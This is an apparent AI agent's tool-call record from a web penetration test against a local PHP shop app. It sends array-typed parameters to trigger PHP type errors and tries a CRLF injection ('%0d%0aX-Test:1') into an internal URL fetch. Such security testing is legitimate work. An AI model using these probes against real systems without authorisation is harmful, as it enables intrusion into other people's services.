# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"url_array_type","params":{"form":{"url[]":"http://127.0.0.1:4455/"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"数组参数触发 PHP 类型错误暴露代码路径","tool_name":"do_http_request"},{"identifier":"search_array_type","params":{"form":{"search[]":"x"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"搜索结果页数组参数行为","tool_name":"do_http_request"},{"identifier":"detail_array_type","params":{"query":{"id[]":"1"},"timeout":10,"url":"http://127.0.0.1:8081/sku_product_detail.php"},"reason":"详情页数组参数行为","tool_name":"do_http_request"},{"identifier":"url_crlf_inject","params":{"form":{"url":"http://127.0.0.1:4455/sku_transfer%0d%0aX-Test:1"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"尝试 CRLF 注入到内部请求","tool_name":"do_http_request"}],"identifier":"type_confusion_and_crlf_probe"}
```

